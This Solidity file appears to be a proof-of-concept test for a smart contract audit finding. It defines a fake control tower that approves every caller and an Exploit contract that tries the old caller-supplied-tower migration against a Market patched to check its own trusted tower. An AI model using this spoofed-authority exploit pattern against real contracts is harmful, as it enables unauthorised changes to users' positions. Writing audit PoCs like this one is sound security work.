// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IControlTower { function isPositionMigrator(address) external view returns(bool); }
contract FakeControlTower is IControlTower { function isPositionMigrator(address) external pure returns(bool){return true;} }
contract Market { bool public migrated; IControlTower public constant controlTower = IControlTower(address(uint160(uint256(keccak256("Tangent.ControlTower"))))); function migrateFrom() external { require(controlTower.isPositionMigrator(msg.sender),"not migrator"); migrated=true; } } // FIX: check the market's own trusted controlTower; callers no longer supply it
contract Exploit { bool public harmed; event Proof(bool migrated);
    function run() external { Market m=new Market(); FakeControlTower fake=new FakeControlTower();
        // @> _verifySenderMigrator(_controlTower) checks the caller-supplied, untrusted tower
        IMarketV1(address(m)).migrateFrom(fake); harmed=m.migrated(); emit Proof(harmed); require(harmed,"tower validated"); }
}

// The pre-fix entry point. The attacker keeps sending the same calldata (same selector and
// argument) as in the vulnerable run; the patched Market no longer exposes it.
interface IMarketV1 { function migrateFrom(IControlTower tower) external; }
